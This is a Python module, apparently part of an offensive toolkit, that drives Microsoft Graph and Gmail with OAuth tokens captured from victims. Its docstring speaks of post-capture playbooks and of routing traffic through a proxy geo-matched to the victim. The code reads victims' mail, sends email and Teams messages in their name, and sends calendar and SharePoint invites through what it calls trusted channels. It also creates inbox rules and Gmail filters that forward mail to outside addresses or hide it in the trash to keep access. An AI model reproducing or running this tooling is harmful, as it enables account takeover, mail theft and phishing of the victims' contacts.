"""Microsoft Graph + Gmail clients over captured OAuth tokens.

These are deliberately thin: one ``request`` funnel, typed helpers for the
actions post-capture playbooks need (mailbox triage, reply-chain, inbox-rule
persistence, calendar invites, Teams messages, SharePoint invites/uploads,
Gmail equivalents). All traffic goes through the operator's egress proxy
when configured, so Graph calls originate geo-matched to the victim.
"""
from __future__ import annotations

import base64
from typing import Any

from ..util import proxies_dict, ua


class ApiError(RuntimeError):
    def __init__(self, status: int, payload: Any, context: str = "") -> None:
        detail = ""
        if isinstance(payload, dict):
            err = payload.get("error") or {}
            detail = err.get("message") or err.get("code") or str(payload)[:200]
        super().__init__(f"{context} HTTP {status}: {detail}")
        self.status = status
        self.payload = payload


class _BaseClient:
    def __init__(self, access_token: str, *, base_url: str, proxies: str | None = None,
                 session: Any = None, timeout: float = 30.0) -> None:
        self.access_token = access_token
        self.base_url = base_url.rstrip("/")
        self.proxies = proxies_dict(proxies or "")
        self.session = session
        self.timeout = timeout

    def request(self, method: str, path: str, *, json_body: Any = None,
                params: dict[str, str] | None = None) -> tuple[int, Any]:
        import requests

        fn = self.session.request if self.session is not None else requests.request
        url = path if path.startswith("http") else f"{self.base_url}/{path.lstrip('/')}"
        r = fn(method, url, json=json_body, params=params, timeout=self.timeout,
               proxies=self.proxies,
               headers={"Authorization": f"Bearer {self.access_token}",
                        "Accept": "application/json", "User-Agent": ua()})
        try:
            payload = r.json()
        except Exception:
            payload = {"raw": (r.text or "")[:500]}
        return int(r.status_code), payload

    def call(self, method: str, path: str, *, json_body: Any = None,
             params: dict[str, str] | None = None, ok=(200, 201, 202, 204)) -> Any:
        status, payload = self.request(method, path, json_body=json_body, params=params)
        if status not in ok:
            raise ApiError(status, payload, f"{method} {path}")
        return payload


class GraphClient(_BaseClient):
    def __init__(self, access_token: str, *, base_url: str = "https://graph.microsoft.com/v1.0",
                 proxies: str | None = None, session: Any = None, timeout: float = 30.0) -> None:
        super().__init__(access_token, base_url=base_url, proxies=proxies, session=session, timeout=timeout)

    # identity / mailbox -------------------------------------------------
    def me(self) -> dict[str, Any]:
        return self.call("GET", "/me")

    def messages(self, *, top: int = 5, folder: str = "inbox", search: str = "") -> list[dict[str, Any]]:
        params = {"$top": str(top), "$select": "id,subject,from,receivedDateTime,bodyPreview,conversationId"}
        if search:
            params["$search"] = f'"{search}"'
        data = self.call("GET", f"/me/mailFolders/{folder}/messages", params=params)
        return list(data.get("value") or [])

    def get_message(self, message_id: str) -> dict[str, Any]:
        return self.call("GET", f"/me/messages/{message_id}", params={"$select": "id,subject,from,toRecipients,body,conversationId"})

    def send_mail(self, *, to: list[str], subject: str, body_text: str = "", body_html: str = "") -> dict[str, Any]:
        content = body_html or body_text
        payload = {
            "message": {
                "subject": subject,
                "body": {"contentType": "HTML" if body_html else "Text", "content": content},
                "toRecipients": [{"emailAddress": {"address": a}} for a in to],
            },
            "saveToSentItems": True,
        }
        self.call("POST", "/me/sendMail", json_body=payload, ok=(202,))
        return {"sent_to": to, "subject": subject}

    def reply_message(self, message_id: str, *, body_text: str = "", body_html: str = "") -> dict[str, Any]:
        payload = {"comment": body_html or body_text,
                   "message": {"body": {"contentType": "HTML" if body_html else "Text",
                                        "content": body_html or body_text}}}
        self.call("POST", f"/me/messages/{message_id}/reply", json_body=payload, ok=(202,))
        return {"replied_to": message_id}

    # persistence: inbox rules ------------------------------------------
    def list_rules(self) -> list[dict[str, Any]]:
        data = self.call("GET", "/me/mailFolders/inbox/messageRules")
        return list(data.get("value") or [])

    def create_inbox_rule(self, *, name: str, subject_contains: str = "",
                          forward_to: list[str] | None = None,
                          move_to_deleted: bool = False,
                          stop_processing: bool = True) -> dict[str, Any]:
        conditions: dict[str, Any] = {}
        if subject_contains:
            conditions["subjectContains"] = [subject_contains]
        actions: dict[str, Any] = {"stopProcessingRules": stop_processing}
        if forward_to:
            actions["forwardTo"] = [{"emailAddress": {"address": a}} for a in forward_to]
        if move_to_deleted:
            actions["moveToFolder"] = "Deleted Items"
            actions["permanentDelete"] = False
        return self.call("POST", "/me/mailFolders/inbox/messageRules", json_body={
            "displayName": name, "sequence": 1, "isEnabled": True,
            "conditions": conditions, "actions": actions,
        })

    # trusted-channel delivery ------------------------------------------
    def create_event(self, *, subject: str, start_iso: str, end_iso: str,
                     attendees: list[str], body_html: str = "", tz: str = "UTC") -> dict[str, Any]:
        payload = {
            "subject": subject,
            "body": {"contentType": "HTML", "content": body_html or subject},
            "start": {"dateTime": start_iso, "timeZone": tz},
            "end": {"dateTime": end_iso, "timeZone": tz},
            "attendees": [{"emailAddress": {"address": a}, "type": "required"} for a in attendees],
        }
        return self.call("POST", "/me/events", json_body=payload)

    def teams_message(self, *, recipient: str, text_html: str) -> dict[str, Any]:
        """Send a Teams chat message as the token owner to an external/internal user."""
        chat = self.call("POST", "/chats", json_body={
            "members": [{
                "@odata.type": "#microsoft.graph.aadUserConversationMember",
                "roles": ["owner"],
                "user@odata.bind": f"https://graph.microsoft.com/v1.0/users('{recipient}')",
            }],
        })
        chat_id = str(chat.get("id") or "")
        if not chat_id:
            raise ApiError(502, {"error": {"message": "Teams chat creation returned no chat id"}}, "teams")
        msg = self.call("POST", f"/chats/{chat_id}/messages",
                        json_body={"body": {"contentType": "html", "content": text_html}})
        return {"chat_id": chat_id, "message_id": msg.get("id", "")}

    # SharePoint / OneDrive ----------------------------------------------
    def drive_root_children(self) -> list[dict[str, Any]]:
        data = self.call("GET", "/me/drive/root/children")
        return list(data.get("value") or [])

    def invite_sharepoint_item(self, *, drive_id: str, item_id: str, recipients: list[str],
                               message: str = "", role: str = "read") -> dict[str, Any]:
        payload = {
            "recipients": [{"email": a} for a in recipients],
            "message": message,
            "requireSignIn": True,
            "sendInvitation": True,
            "roles": [role],
        }
        data = self.call("POST", f"/drives/{drive_id}/items/{item_id}/invite", json_body=payload, ok=(202, 200))
        return {"invited": recipients, "response": data if isinstance(data, dict) else {}}

    def drive_upload_text(self, *, name: str, text: str) -> dict[str, Any]:
        # Simple upload <5MB: PUT content directly.
        import requests

        url = f"{self.base_url}/me/drive/root:/{name}:/content"
        put = self.session.put if self.session is not None else requests.put
        r = put(url, data=text.encode("utf-8"), timeout=self.timeout,
                proxies=self.proxies,
                headers={"Authorization": f"Bearer {self.access_token}",
                         "Content-Type": "text/plain", "User-Agent": ua()})
        try:
            payload = r.json()
        except Exception:
            payload = {"raw": (r.text or "")[:300]}
        if r.status_code not in (200, 201):
            raise ApiError(int(r.status_code), payload, "drive upload")
        return {"name": name, "id": payload.get("id", "")}


def urllib_quote(s: str) -> str:
    import urllib.parse

    return urllib.parse.quote(s, safe="")


class GmailClient(_BaseClient):
    def __init__(self, access_token: str, *, base_url: str = "https://gmail.googleapis.com/gmail/v1",
                 proxies: str | None = None, session: Any = None, timeout: float = 30.0) -> None:
        super().__init__(access_token, base_url=base_url, proxies=proxies, session=session, timeout=timeout)

    def profile(self) -> dict[str, Any]:
        return self.call("GET", "/users/me/profile")

    def messages(self, *, top: int = 5, query: str = "") -> list[dict[str, Any]]:
        params = {"maxResults": str(top)}
        if query:
            params["q"] = query
        data = self.call("GET", "/users/me/messages", params=params)
        out = []
        for ref in (data.get("messages") or [])[:top]:
            try:
                out.append(self.get_message(str(ref.get("id", ""))))
            except Exception:
                continue
        return out

    def get_message(self, message_id: str) -> dict[str, Any]:
        data = self.call("GET", f"/users/me/messages/{message_id}", params={"format": "metadata"})
        headers = {h.get("name", ""): h.get("value", "") for h in (data.get("payload") or {}).get("headers") or []}
        snippet = str(data.get("snippet") or "")
        return {"id": data.get("id", ""), "subject": headers.get("Subject", ""),
                "from": headers.get("From", ""), "snippet": snippet[:300]}

    def send_mail(self, *, to: list[str], subject: str, body_text: str = "") -> dict[str, Any]:
        raw = (f"To: {', '.join(to)}\r\nSubject: {subject}\r\n"
               f"Content-Type: text/plain; charset=utf-8\r\n\r\n{body_text}")
        encoded = base64.urlsafe_b64encode(raw.encode()).decode()
        data = self.call("POST", "/users/me/messages/send", json_body={"raw": encoded})
        return {"sent_to": to, "subject": subject, "id": data.get("id", "")}

    def create_hide_filter(self, *, subject_contains: str, forward_to: str = "",
                           delete: bool = True) -> dict[str, Any]:
        action: dict[str, Any] = {"removeLabelIds": []}
        if delete:
            action["addLabelIds"] = ["TRASH"]
        if forward_to:
            action["forward"] = forward_to
        return self.call("POST", "/users/me/settings/filters", json_body={
            "criteria": {"query": f"subject:({subject_contains})"},
            "action": action,
        })
